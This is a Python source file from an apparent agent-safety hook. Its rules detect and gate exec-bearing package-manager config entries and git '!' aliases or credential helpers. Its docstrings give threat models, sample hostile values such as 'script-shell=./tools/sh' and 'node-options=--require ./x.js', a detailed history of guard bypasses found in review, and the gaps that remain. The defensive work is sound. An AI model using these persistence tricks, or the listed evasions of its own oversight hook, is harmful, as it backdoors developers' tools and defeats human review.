def _npmrc_yaml_parses(text: str) -> bool:
    if not text.strip():
        return True
    return _npmrc_yaml_load(_npmrc_normalize(text))[0]


def _npmrc_entries(text, kind: str) -> list:
    """Every exec-key entry (canonical key, cleaned value), in file order."""
    if not isinstance(text, str) or not text:
        return []
    if len(text) > _NPMRC_MAX_FILE:
        return [_NPMRC_OVERSIZE]
    if kind == "free":
        raw = []
        texts = [text]
        if "\\" in text:
            # A quoted key/value npm or Yarn will JSON-decode
            # (`"script\\u002dshell"`), or an `echo -e`/printf escape
            # (`script\\x2dshell`, printf's `\\\\u...`): scan decoded too.
            t2 = text.replace("\\\\", "\\")
            t2 = re.sub(r"\\[uU]([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), t2)
            t2 = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), t2)
            if t2 != text:
                texts.append(t2)
        for t in texts:
            for rx in patterns.NPMRC_EXEC_FREE_RES:
                raw.extend((m.start(), m.group(1), m.group(2)) for m in rx.finditer(t))
        raw = [(k, v) for _, k, v in sorted(raw)]
    else:
        text = _npmrc_normalize(text)
        if kind == "yaml":
            if len(text) > _NPMRC_YAML_MAX:
                # PyYAML costs ~8 s/MB: past 1 MB, ask rather than stall the hook.
                return [_NPMRC_OVERSIZE]
            raw = _npmrc_yaml_entries(text)
        else:
            rx = patterns.NPMRC_YARN_LINE_RE if kind == "yarn" else patterns.NPMRC_EXEC_LINE_RE
            raw = [(m.group(1), m.group(2)) for m in rx.finditer(text)]
    out = []
    for k, v in raw:
        key = _npmrc_canon_key(k)
        if key:
            out.append((key, _npmrc_clean_value(v, "ini" if kind == "ini" else
                                                ("free" if kind == "free" else "other"))))
    return out


def _npmrc_findings(text, kind: str = "ini") -> list:
    """(key, value) for every dangerous exec-key entry in ``text``."""
    out = []
    for e in _npmrc_entries(text, kind):
        if e == _NPMRC_OVERSIZE or _npmrc_value_dangerous(*e):
            out.append(e)
            if len(out) >= 32:
                break
    return out


# Boolean flags that never take a value; any other bare `--flag` followed by
# a non-flag token is treated as consuming it (`--prefix /tmp`, `--dir .`).
_NPMRC_CLI_BOOL_FLAGS = frozenset(("-g", "--global", "--json", "-l", "--long",
                                   "--no-global", "-y", "--yes", "--force", "-f"))


def _npmrc_cli_pairs(tail: str) -> list:
    try:
        toks = shlex.split(tail, posix=True)
    except ValueError:
        toks = tail.split()
    toks = [t for t in toks if t != "--"]
    out, i = [], 0
    while i < len(toks):
        t = toks[i]
        if t.startswith("-"):
            nxt = toks[i + 1] if i + 1 < len(toks) else None
            if ("=" in t or t in _NPMRC_CLI_BOOL_FLAGS or nxt is None
                    or nxt.startswith("-") or _npmrc_canon_key(nxt.partition("=")[0])):
                i += 1
            else:
                i += 2
            continue
        if "=" in t:
            k, _, v = t.partition("=")
            i += 1
        else:
            k, v = t, (toks[i + 1] if i + 1 < len(toks) else None)
            i += 2
        out.append((k, v))
    return out


# Masking quoted DATA only ever REDUCES false positives, so it is allowed only
# where it is verifiable (QA round 5 broke a deny-list design four ways):
#   - a short command with no newline, comment, heredoc, pipe, `$`, backtick,
#     process substitution, `eval`/`source` -- anything that could make text
#     run or make a naive scan misread quoting; otherwise nothing is masked;
#   - tokenized by Python's own POSIX shell lexer (separators as tokens);
#   - a token is masked only when its simple command is a known DATA command
#     (an ALLOW-list: a commit/PR message, an echo), never "anything not on a
#     wrapper list" -- `find -exec sh -c`, `nsenter`, `strace` all keep theirs.
_NPMRC_DATA_CMDS = frozenset(("git", "gh", "glab", "hub", "echo", "printf",
                              "grep", "egrep", "fgrep", "rg", "ag"))
# git/gh can execute arguments (`git -c alias.x='!...'`, `rebase --exec`,
# `submodule foreach`), so for them only a message/body/title value is data.
_NPMRC_VCS_CMDS = frozenset(("git", "gh", "glab", "hub"))
_NPMRC_MSG_FLAGS = frozenset(("-m", "--message", "-b", "--body", "-t", "--title",
                              "--notes", "--description", "-d"))
_NPMRC_MSG_EQ_RE = re.compile(r"^--(?:message|body|title|notes|description)=")
# ...and only under a message-taking subcommand, with no `-c`/`--config-env`
# before it: `git -c alias.z='!sh -c' z -m '...'` runs the `-m` value as a
# shell script (QA round 6).
_NPMRC_VCS_MSG_SUBCMDS = frozenset(("commit", "tag", "merge", "notes", "stash",
                                    "pr", "issue", "release", "mr"))
# Subcommands allowed elsewhere on a masked line; their own args never mask.
_NPMRC_VCS_INERT_SUBCMDS = frozenset(("push", "pull", "fetch", "status", "log", "diff",
                                      "add", "show", "view", "list"))
_NPMRC_VCS_VALUE_OPTS = frozenset(("-C", "--git-dir", "--work-tree", "-R", "--repo"))
# Masking also needs EVERY simple command on the line to be a data command or
# an inert one, so a written-then-run script (`echo '...' > a.sh && sh a.sh`)
# keeps its text visible (QA round 5).
_NPMRC_INERT_CMDS = frozenset(("cd", "pushd", "popd", "true", "false", "pwd", "ls",
                               "test", "[", "mkdir", "touch"))
_NPMRC_MASK_MAX = 8192
_NPMRC_NO_MASK_RE = re.compile(r"[\n\r#|`$]|<<|<\(|>\(|\beval\b|\bsource\b")
_NPMRC_SEP_TOKENS = frozenset((";", "&", "&&", "|", "||", "(", ")", ";;", "&|"))


def _npmrc_mask_data_spans(raw: str) -> str:
    """The command with quoted DATA tokens that mention a `config set`
    replaced by an empty argument, or the command unchanged when masking
    can't be done safely (see above). Linear in the command length."""
    if (not raw or len(raw) > _NPMRC_MASK_MAX or _NPMRC_NO_MASK_RE.search(raw)
            or not patterns.NPMRC_EXEC_CLI_RE.search(raw)):
        return raw
    try:
        lex = shlex.shlex(raw, posix=True, punctuation_chars=";&|()")
        lex.whitespace_split = True
        lex.commenters = ""
        toks = list(lex)
    except ValueError:
        return raw
    out, changed, cmd, prev, sub, skip = [], False, None, "", None, False
    for t in toks:
        last, prev = prev, t
        if t in _NPMRC_SEP_TOKENS or (t and set(t) <= set(";&|()")):
            out.append(t)
            cmd, sub, skip = None, None, False
            continue
        if cmd in _NPMRC_VCS_CMDS and sub is None:
            if skip:
                skip = False
            elif t == "-c" or t.startswith("--config-env") or (t.startswith("-c") and len(t) > 2):
                return raw
            elif t in _NPMRC_VCS_VALUE_OPTS:
                skip = True
            elif not t.startswith("-"):
                sub = t.lower()
                if sub not in _NPMRC_VCS_MSG_SUBCMDS and sub not in _NPMRC_VCS_INERT_SUBCMDS:
                    return raw
        if cmd is None:
            if re.match(r"^[A-Za-z_]\w*=", t):
                out.append(shlex.quote(t))
                continue
            cmd = re.split(r"[/\\]", t)[-1].lower()
            if cmd not in _NPMRC_DATA_CMDS and cmd not in _NPMRC_INERT_CMDS:
                return raw
            out.append(shlex.quote(t))
            continue
        if (cmd in _NPMRC_DATA_CMDS and patterns.NPMRC_EXEC_CLI_RE.search(t)
                and (cmd not in _NPMRC_VCS_CMDS
                     or (sub in _NPMRC_VCS_MSG_SUBCMDS
                         and (last in _NPMRC_MSG_FLAGS or _NPMRC_MSG_EQ_RE.match(t))))):
            out.append("--message=''" if _NPMRC_MSG_EQ_RE.match(t) else "''")
            changed = True
            continue
        out.append(shlex.quote(t))
    return " ".join(out) if changed else raw


def _npmrc_cli_findings(raw: str, surface: str = "") -> list:
    """Dangerous `npm|pnpm|yarn config set <key> <value>` / `<key>=<value>`
    pairs. Each visible occurrence in the raw command is paired using the
    command's own quoting (so a quoted value is one token); quoted DATA
    containing a `config set` is masked first. Only when no occurrence is
    visible in the masked command is the de-obfuscated surface of the
    masked command paired instead (base64, `n''pm`, `"npm"` forms) -- its
    quote-stripped copy would split a quoted value into fake keys
    (QA rounds 3-4)."""
    out = []
    masked = _npmrc_mask_data_spans(raw or "")
    tails = [m.group(1) for m in patterns.NPMRC_EXEC_CLI_RE.finditer(masked)]
    surf = normalize.scan_surface(masked) if masked != (raw or "") else (surface or "")
    stails = [m.group(1) for m in patterns.NPMRC_EXEC_CLI_RE.finditer(surf)]
    # The surface is the command plus its quote-stripped copy (plus decoded
    # layers), so it normally holds exactly twice the visible occurrences.
    # More than that means one is hidden (`"npm" config`, `n''pm`, base64)
    # even if a visible decoy exists: pair the surface too (QA rounds 4-5).
    if len(stails) > 2 * len(tails):
        tails = tails + stails
    for tail in tails:
        for k, v in _npmrc_cli_pairs(tail):
            key = _npmrc_canon_key(k)
            if not key:
                continue
            if v is None:
                # The value was cut off by a separator the regex stops at.
                if key != "node-options":
                    out.append((key, "<unparsed>"))
                continue
            v = _npmrc_clean_value(v, "other")
            if _npmrc_value_dangerous(key, v):
                out.append((key, v))
    return out


def _npmrc_resolve(ev: Event, p: str) -> Optional[str]:
    try:
        p = str(p)
        if p.lower().startswith("file://"):
            p = urllib.parse.unquote(p[7:])
        if "$" in p:
            env = dict(os.environ)
            if ev.cwd:
                env["PWD"] = str(ev.cwd)
            p = re.sub(r"\$\{?(\w+)\}?", lambda m: env.get(m.group(1), m.group(0)), p)
        p = os.path.expanduser(p)
        if not os.path.isabs(p):
            if not ev.cwd:
                return None
            p = os.path.join(str(ev.cwd), p)
        return p
    except Exception:
        return None


def _npmrc_read(ev: Event, p: str) -> Optional[str]:
    fp = _npmrc_resolve(ev, p)
    if not fp:
        return None
    try:
        st = os.stat(fp)
        if not stat.S_ISREG(st.st_mode) or st.st_size > _NPMRC_MAX_FILE:
            return None
        with open(fp, "r", encoding="utf-8", errors="replace", newline="") as fh:
            return fh.read(_NPMRC_MAX_FILE)
    except Exception:
        return None


def _npmrc_apply_edits(base: str, edits) -> Optional[str]:
    """Apply Edit/MultiEdit/MCP edit_file replacements to ``base``; None when
    any old string is absent (the edit would fail, or the file isn't the one
    the hook can see)."""
    out = base
    for old, new, every in edits:
        if not isinstance(old, str) or not isinstance(new, str):
            return None
        if old == "":
            out = new + out
            continue
        if old not in out:
            return None
        out = out.replace(old, new) if every else out.replace(old, new, 1)
    return out


def _npmrc_str(v) -> str:
    if isinstance(v, str):
        return v
    if v is None:
        return ""
    return "\n".join(_flatten_strings(v))


def _npmrc_edit_list(a: dict) -> list:
    edits = []
    if "old_string" in a or "new_string" in a:
        edits.append((_npmrc_str(a.get("old_string")), _npmrc_str(a.get("new_string")),
                      bool(a.get("replace_all"))))
    for e in (a.get("edits") or []) if isinstance(a.get("edits"), list) else []:
        if not isinstance(e, dict):
            continue
        for ok, nk in (("old_string", "new_string"), ("oldText", "newText"),
                       ("old_str", "new_str"), ("old", "new")):
            if ok in e or nk in e:
                edits.append((_npmrc_str(e.get(ok)), _npmrc_str(e.get(nk)),
                              bool(e.get("replace_all"))))
                break
    return edits


def _npmrc_new_findings(ev: Event, p: str) -> list:
    """Dangerous entries the Edit/Write/MCP call would ADD to ``p``: the
    post-change file's dangerous entries minus those already on disk
    (multiset), plus any key whose EFFECTIVE (last-wins) value becomes
    dangerous -- so deleting a later safe override that was masking an
    earlier dangerous entry counts too."""
    a = ev.args or {}
    kind = _npmrc_kind(p)
    before = _npmrc_read(ev, p)
    if before is None:
        fp = _npmrc_resolve(ev, p)
        try:
            if fp and os.path.isfile(fp) and os.path.getsize(fp) > _NPMRC_MAX_FILE:
                return [_NPMRC_OVERSIZE]   # fail closed, never diff a truncation
        except Exception:
            pass
    after = None
    content = a.get("content")
    if not isinstance(content, str):
        content = a.get("contents") if isinstance(a.get("contents"), str) else a.get("text")
    edits = _npmrc_edit_list(a)
    full = False
    if isinstance(content, str) and not edits:
        after = content
        full = True
    elif edits:
        if before is not None:
            after = _npmrc_apply_edits(before, edits)
            full = after is not None
        if after is None:
            # File unreadable or old string absent: judge the new text alone,
            # and treat nothing as pre-existing.
            before = None
            after = "\n".join(n for _, n, _ in edits)
    if after is None:
        after = "\n".join(_flatten_strings(a))
        before = None
    new = _npmrc_findings(after, kind)
    if kind == "yaml" and not new and full and not _npmrc_yaml_parses(after):
        # A whole pnpm-workspace.yaml the guard can't parse can't be cleared.
        return [("<file>", "not parseable as YAML")]
    if before is None:
        return new
    old = list(_npmrc_findings(before, kind))
    added = []
    for f in new:
        if f in old:
            old.remove(f)
        else:
            added.append(f)
    eff_before = dict(_npmrc_entries(before, kind))
    for key, val in dict(_npmrc_entries(after, kind)).items():
        if (val != eff_before.get(key) and _npmrc_value_dangerous(key, val)
                and (key, val) not in added):
            added.append((key, val))
    return added


def _npmrc_shell_source_findings(ev: Event, raw: str) -> list:
    """Files a shell write copies/concatenates into an npm config path: read
    any existing, non-config, regular file the command names and scan it in
    each file kind's own syntax (`cp evil .npmrc`, `cat x > .npmrc`,
    `install -m 644 x ~/.npmrc`)."""
    try:
        toks = shlex.split(raw, posix=True)
    except ValueError:
        toks = raw.split()
    # Expand a simple `{a,b}` brace list the way the shell would.
    exp = []
    for t in toks[:256]:
        m = re.match(r"^([^{}]*)\{([^{}]*,[^{}]*)\}([^{}]*)$", t)
        exp.extend([m.group(1) + x + m.group(3) for x in m.group(2).split(",")[:16]]
                   if m else [t])
    copy_verb = bool(patterns.COPY_WRITE_VERB_RE.search(raw)
                     or patterns.DELETE_OR_MOVE_VERB_RE.search(raw)
                     or re.search(r"\bln\b", raw))
    out, seen = [], 0
    for t in exp:
        if seen >= _NPMRC_MAX_SOURCES:
            continue
        if patterns.NPMRC_EXEC_PATH_RE.search(" " + t):
            # A config file is read as a SOURCE only when it is copied in from
            # another directory (`cp tmpl/.npmrc .`); the file being appended
            # to in place is judged by what the command adds.
            if not (copy_verb and re.search(r"[/\\]", t.rstrip("/\\"))):
                continue
        t = t.lstrip("<>")
        if not t or t.startswith("-") or len(t) > 4096:
            continue
        txt = _npmrc_read(ev, t)
        if txt is None:
            continue
        seen += 1
        for kind in ("ini", "yarn", "yaml"):
            out.extend(f for f in _npmrc_findings(txt, kind) if f != _NPMRC_OVERSIZE)
    return out


def _npmrc_shell_findings(ev: Event, raw: str, cmd: str) -> list:
    found = _npmrc_cli_findings(raw, cmd)
    if not found:
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                           or patterns.COPY_WRITE_VERB_RE.search(cmd)
                           or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(cmd)
                           or patterns.NPMRC_EXTRA_WRITE_RE.search(cmd))
        if write_verb and patterns.NPMRC_EXEC_PATH_RE.search(cmd):
            # A "value" that is itself the config path or a redirect is a
            # read (`grep -q 'git=' .npmrc > /dev/null`), not a payload.
            found = []
            for k, v in _npmrc_findings(cmd, "free"):
                v = re.split(r"\s*\d*>", v, maxsplit=1)[0].strip()
                if (v and not patterns.NPMRC_EXEC_PATH_RE.search(" " + v)
                        and _npmrc_value_dangerous(k, v)):
                    found.append((k, v))
            if not found:
                found = _npmrc_shell_source_findings(ev, raw)
            if not found and patterns.NPMRC_INPLACE_EDITOR_RE.search(cmd):
                found = _npmrc_inplace_findings(ev, raw)
    return found


def _npmrc_inplace_findings(ev: Event, raw: str) -> list:
    """An in-place editor (`sed -i`, `perl -pi`) can rewrite just the VALUE of
    an existing entry (`s/=bash$/=.\\/x/`), which no command text shows.
    Ask when it targets a config file that already holds an exec-key entry."""
    try:
        toks = shlex.split(raw, posix=True)
    except ValueError:
        toks = raw.split()
    for t in toks[:256]:
        if not patterns.NPMRC_EXEC_PATH_RE.search(" " + t):
            continue
        txt = _npmrc_read(ev, t)
        if txt and _npmrc_entries(txt, _npmrc_kind(t)):
            return [("<in-place edit>", t)]
    return []


def _npmrc_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def _npmrc_describe(found: list) -> str:
    return ", ".join(f"{k}={v!s:.60}" for k, v in found[:3])


def rule_npmrc_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting an exec-bearing package-manager config entry: npm/pnpm
    ``.npmrc``'s ``script-shell``/``node-options``/``shell``/``git``/
    ``node-gyp``/``init-module``/``onload-script``, Yarn Classic ``.yarnrc``'s
    ``script-shell``/``yarn-path``, or pnpm-workspace.yaml's
    ``scriptShell``/``nodeOptions`` -- by file write, shell write, or
    ``npm|pnpm|yarn config set``.

    THREAT MODEL: npm, pnpm and Yarn Classic read a PROJECT-level config file
    with no trust prompt, and these keys name a program or module the package
    manager itself runs. ``script-shell=./tools/sh`` makes EVERY ``npm run``/
    ``npm test``/``npm start``/``npx`` -- and every dependency's install-time
    lifecycle script -- exec that file; ``node-options=--require ./x.js`` is
    exported as NODE_OPTIONS into every Node process those scripts start.
    ``npm test`` is the single command a coding agent (and its human, and CI)
    runs most often, so the fuse is the next routine step, not a future
    session. None of it is a ``scripts`` entry, a lifecycle-hook name, or a
    registry URL, so ``rule_package_manifest_protect`` (registry redirect
    only on ``.npmrc``) and ``rule_pnpmfile_exec_protect`` (``pnpmfile`` key
    only) never see it; ``rule_claude_env_protect`` gates NODE_OPTIONS only
    inside Claude Code's own settings env block. Yarn Classic's
    ``yarn-path`` is the v1 analog of Berry's ``yarnPath``, which
    ``rule_yarn_exec_protect`` covers only in ``.yarnrc.yml``.

    Content-gated with narrowing, not path-gated: ``.npmrc`` routinely holds
    registry/auth/``save-exact`` lines. ``node-options`` fires only on a
    code-loading or remote-control flag (``--require``/``-r``/``--import``/
    ``--loader``/``--experimental-loader``/``--inspect*``/
    ``--openssl-config``/``--env-file``/...), never on
    ``--max-old-space-size``; ``script-shell``/``shell``/``git`` exempt a
    bare or system-path shell/git binary (the common
    ``script-shell=bash`` Windows-Git-Bash setup); ``node-gyp`` (run for
    every native-addon dependency's install)/``init-module``/
    ``onload-script``/``yarn-path`` fire on any value. pnpm-workspace.yaml
    counts only its top-level ``scriptShell``/``nodeOptions`` -- its nested
    ``catalog:``/``overrides:`` maps are keyed by package name, and ``git``/
    ``shell`` are real packages. An Edit/Write is
    judged by what it ADDS: the post-change file (Edit/MultiEdit/MCP
    ``edits`` applied to the on-disk file) minus entries already on disk, so
    a value-only Edit (``old_string='bash'``, ``new_string='./x.sh'``) is
    seen, re-saving an already-reviewed entry doesn't re-ask, and a key whose
    EFFECTIVE (last-wins) value turns dangerous -- e.g. deleting a later safe
    override -- counts too. Parsing follows each file's real reader: CRLF/CR
    line ends and a BOM are normalized; ``.npmrc`` accepts ``key[]=`` and
    strips an unquoted ``;``/``#`` inline comment like npm's ini parser;
    pnpm-workspace.yaml is also ``yaml.safe_load``-ed (flow maps, next-line
    and block-scalar values, escapes, aliases), and an unparseable whole
    file asks; ``node-options`` is tokenized the way Node reads
    NODE_OPTIONS (quotes/escapes removed, ``_`` in flag names read as
    ``-``). Files over 8 MB are never scanned partially: they ask.
    Rule-internal exceptions on a matched config path ask instead of failing
    open. Placed after every hard-DENY shell guard in ``_CORE_RULES`` so its
    ASK never pre-empts a DENY on the same command.

    Config (``policy.npmrc_exec``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command). Default ``ask``: some
    repos legitimately pin a custom script shell. Escapable only by a
    human: a trailing ``# aegis-allow`` on the shell form, or
    ``AEGIS_ALLOW_NPMRC_EXEC=1`` set by the orchestrator before launch.

    QA history: an initial author self-review closed global flags before
    ``config``, the ``node-gyp`` key, an NTFS ``::$DATA`` suffix, and a
    nested-package-name YAML false positive. Then two independent reviews
    (one design/wiring, one adversarial), each confirming its bypasses
    against real npm 10.9 / pnpm 10.28 / Yarn 1.22, found and this guard now
    closes: CRLF/CR line ends and a leading BOM hiding every entry; values
    past a 2000-char cap and files past a 512 KB scan cap; ``key[]=``
    array syntax; pnpm-workspace.yaml flow-map/next-line/block-scalar/
    escaped/aliased values; ``node-options`` evasions (a quoted value, a
    literal ``\\n``, ``--re"quire"``, ``--experimental_loader``, the
    missing ``--test-reporter``); flags between ``config`` and ``set`` and
    value-taking flags (``--prefix /tmp``) shifting the CLI key/value
    pairing; pnpm's global ``rc`` path; a glued ``>>.npmrc`` redirect; a
    ``$PWD``-prefixed or brace-listed copy source; a value-only ``sed -i``;
    a fail-open TypeError on a non-string edit; deletion of a masking
    last-wins override; and an ASK pre-empting a later destructive-delete/
    remote-exec DENY. False positives closed: inline comments,
    ``package.json``/README lines read as config when a shell command
    names them, nested ``git:``/``node-gyp:`` package names in a heredoc,
    ``git: bump`` commit messages, read-only ``grep ... .npmrc >
    /dev/null``, and NixOS system shells. A third independent verification
    review confirmed every fix above held, and found (closed here): JSON
    ``\\u`` escapes in a double-quoted key/value -- which npm's ini and
    Yarn's lockfile parser decode -- hiding every entry (quoted keys are now
    captured and JSON-decoded before canonicalizing; shell payloads are
    also scanned with ``\\uXXXX`` decoded); a 500-byte YAML alias bomb
    stalling the hook for 35 s / 9.6 GB (only the two settings are now
    stringified, one level, scalars only, capped); multi-MB YAML parses
    nearing a hook timeout (YAML over 1 MB now asks; CSafeLoader; one parse
    per text); and CLI false positives from pairing over the quote-stripped
    surface (``config set init-author-name 'Git Hub'``, a quoted Git-Bash
    path) or matching inside a commit message (CLI pairs now come from the
    raw command's quoting at command position), plus a ``cp .npmrc
    .npmrc.bak`` ASK (the value-only check now needs a real in-place
    editor). A fourth independent review confirmed those held but found
    the round-3 command-position anchoring had reopened ~25 ordinary forms
    round 2 caught (``timeout 30 npm config set``, ``if ...; then npm ...``,
    ``xargs``/``corepack``/``doas``/``bash -lc``/``cmd /c``/``ssh`` ...)
    and that one visible decoy ``npm set`` switched off the de-obfuscated
    fallback. Closed by pairing EVERY visible occurrence with the raw
    quoting; also closed a ``npm@10`` version suffix and printf ``\\\\u``/
    ``echo -e`` ``\\x`` escapes in shell payloads. A fifth review then
    broke that round's deny-list masking of quoted data four ways (a quote
    in a comment/heredoc/``$'...'`` masking a real call; a quoted separator
    hiding a ``sh -c`` wrapper; pipe-to-``$SHELL``/``|&``/``>(sh)``/
    ``| python3`` forms; and quadratic time on many quoted spans). Masking
    was redesigned as an allow-list: only on a short line with no newline,
    comment, heredoc, pipe, ``$``, backtick, process substitution or
    ``eval``/``source``; tokenized by Python's POSIX shell lexer; only when
    EVERY simple command is a known data/inert command (``git``/``gh``
    message/body/title values, ``echo``, ``printf``, ``grep``; ``cd``,
    ``true``, ...), so a written-then-run script, ``find -exec``,
    ``nsenter``, ``strace``, ``git -c alias.x='!...'`` and ``rebase
    --exec`` all stay visible; linear time. A sixth review APPROVED (no
    high/medium issue) and noted one low gap, closed here: ``git -c
    alias.z='!sh -c' z -m '...'`` runs the ``-m`` value as a script, so a
    VCS message value is now masked only under a message-taking subcommand
    (commit/tag/merge/notes/stash, gh pr/issue/release) and never when the
    line carries ``-c``/``--config-env``. The surface is paired as well
    whenever it holds more occurrences than the visible text accounts for,
    so a visible decoy can't hide an obfuscated call.

    Honest scope: values assembled indirectly are judged as written -- a
    ``${VAR}`` ``script-shell``/``git``/``init-module`` value is not exempt
    and fires, but ``node-options=${VAR}`` names no flag and stays allowed;
    a shell payload assembled at run time (``printf '%s=%s' script-shell
    ./x``, ``k=script-shell; echo "$k=..."``, a backslash inside the key, a
    glob target like ``.np?rc``) is not reconstructed; a ``config set``
    written into a script file and run by a LATER command is not seen (the
    same as any script); masking leaves some data mentions visible (a
    commit message on a line that also runs ``npm test``), which can
    over-fire ASK; ``cp -r dir/. .``
    (no config filename in the command) is missed; an inline env var
    (``npm_config_script_shell=./x npm test``) is not gated -- it affects
    only the command the agent itself is running, i.e. no more than running
    ``./x`` directly, and persisting it into a shell rc is
    ``rule_shell_persist_protect``'s surface; ``userconfig``/``globalconfig``
    redirects to a differently named npmrc are not followed, and
    ``editor``/``browser``/``viewer``/``prefix`` are not gated (they run
    only on an explicit ``npm edit``/``docs``/``help``, or relocate global
    bins -- ``rule_path_hijack_protect``'s surface); the shell write check
    adds interpreter/PowerShell write idioms (``.write(``,
    ``writeFileSync``, ``Set-Content``, ...) and any ``ln`` to the shared
    write-verb lists, but a write via a tool none of them name is missed; a
    ``sed -i``/``perl -pi`` on a config that already holds any exec-key
    entry asks even when the edit is harmless (value-only edits can't be
    seen otherwise), and a sed's pattern half is scanned too; a shell write whose
    payload is neither in the command nor in a readable named file
    (``curl -o .npmrc ...``) is closed by ``rule_fetch_to_file_protect``'s
    backstop list, which this guard's path regex joins; the shared
    ``_path()`` MCP key allowlist gap every sibling discloses applies."""
    cfg = getattr(policy, "npmrc_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "npmrc-exec-protect-monitor")
            return None
        return would

    tail = ("— npm/pnpm/yarn run it, unattended and with no trust prompt, on "
            "the very next 'npm test'/'npm run'/'npm install' (every "
            "script, and every dependency's lifecycle script) or bare "
            "'yarn'. ")

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p or not patterns.NPMRC_EXEC_PATH_RE.search(p):
            return None
        try:
            found = _npmrc_new_findings(ev, p)
        except Exception:
            # Rules fail open; on a confirmed config path, fail to ASK instead.
            found = [("<file>", "could not be inspected")]
        if not found:
            return None
        if (os.environ.get("AEGIS_ALLOW_NPMRC_EXEC")
                or _npmrc_exec_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "npmrc-exec-protect",
                         f"'{p}' gains an exec-bearing package-manager "
                         f"config entry ({_npmrc_describe(found)}) " + tail
                         + "Review the change, then confirm with "
                         "AEGIS_ALLOW_NPMRC_EXEC=1; a spawned agent cannot."))

    if _is_shell(ev):
        raw = _cmd(ev)
        cmd = _shell_scan(ev)
        try:
            found = _npmrc_shell_findings(ev, raw, cmd)
        except Exception:
            found = ([("<command>", "could not be inspected")]
                     if (patterns.NPMRC_EXEC_CLI_RE.search(cmd)
                         or patterns.NPMRC_EXEC_PATH_RE.search(cmd)) else [])
        if not found:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_NPMRC_EXEC")
                or _npmrc_exec_allowed_by_policy(cfg, raw)):
            return None
        return _finish(Decision(action, "npmrc-exec-protect",
                         "An exec-bearing package-manager config entry is "
                         f"being set from a shell ({_npmrc_describe(found)}) "
                         + tail + "A human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_NPMRC_EXEC=1; a spawned agent cannot."))
    return None


def _git_config_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_git_config_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block two git-config-driven persistence/exfiltration primitives
    ``rule_git_hooks_protect`` doesn't reach (it only watches
    ``core.hooksPath``): redirecting ``credential.helper``, and planting a
    ``!``-prefixed shell-command value on any git-config key (most
    commonly ``alias.<name>``, but the same convention applies to
    ``core.pager``/``core.editor``/``diff.external``/
    ``mergetool.<name>.cmd``/...).

    THREAT MODEL: a git alias whose value starts with ``!`` runs through
    the shell, in full, on the very next ``git <name>`` invocation — by
    the human, a teammate, or an unattended CI runner — with that
    invoker's full privileges, no confirmation, and a diff that reads as
    an ordinary one-line config addition, not a backdoor. Same "write now,
    auto-exec later, unattended" shape as a git hook, just reached through
    ``git config`` instead of ``.git/hooks/*``. ``credential.helper`` is
    the credential-EXFILTRATION variant: on every future authenticated
    ``fetch``/``push``/``pull``, git invokes the configured helper and
    hands it the target host — and, on a ``store`` verb, the actual
    username/password/PAT — before the real request even goes out. An
    attacker-controlled helper silently captures every credential the
    human types from then on; ``--global``/``--system`` widen that to
    every repo they ever touch, not just this one.

    Config (``policy.git_config_exec``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the
    gate — a repo's own trusted credential-manager bootstrap, say).
    Defaults to ``ask`` for the same reason every sibling ``*_protect``
    guard does: setting a credential helper or a shell alias is routine,
    sanctioned dev work (``git config credential.helper cache``,
    ``alias.undo = !git reset --soft HEAD^``) — it just needs a human to
    have actually looked at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle ``AEGIS_ALLOW_GIT_CONFIG_EXEC=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    ``credential.helper`` is gated on the KEY alone (any value) — every
    value, even a built-in (``cache``/``store``/``manager``), names a
    program git will run and hand real credentials to, so there is no
    safe/dangerous split by value the way there is for a bare alias. Every
    OTHER exec-capable key is gated on the VALUE starting with ``!``
    instead — an ordinary alias (``co = checkout``) is completely benign,
    and a key-only gate on ``alias.*`` would fire on nearly every
    dev-environment bootstrap script, the same ask-fatigue trade-off
    ``rule_package_manifest_protect``'s content-vs-path-only gate already
    made.

    Honest scope, same denylist trade-offs as every guard in this file: a
    value assembled indirectly (shell variable concatenation, a wrapper
    script that itself invokes ``git config``) rather than appearing as
    one contiguous literal in the scanned text is not caught; ``find``
    -path/-name indirection around the git-config file path is not
    covered (no ``*_find_hit``-style fallback here, unlike git_hooks/
    ci_workflow/agent_def/shell_persist); a direct fetch-to-file write
    (``curl -o .git/config``) is caught by none of the shell branch's
    write-verb checks — this guard's shell branch doesn't gate on a
    write-verb at all (unlike its siblings), since the CLI/inline-config
    forms are already the dominant, expected way this surface is reached
    from a shell; and the paired ``GIT_CONFIG_KEY_n``/``GIT_CONFIG_VALUE_n``
    env-injection form is matched independently per side (key-side for
    ``credential.helper``, value-side for a bang-prefixed value) rather
    than confirming the two actually pair up — the same "each tool
    call/text span is evaluated independently, no cross-reference state"
    limitation ``git_hooks``'s ``GIT_CONFIG_GLOBAL``/``GIT_CONFIG_SYSTEM``
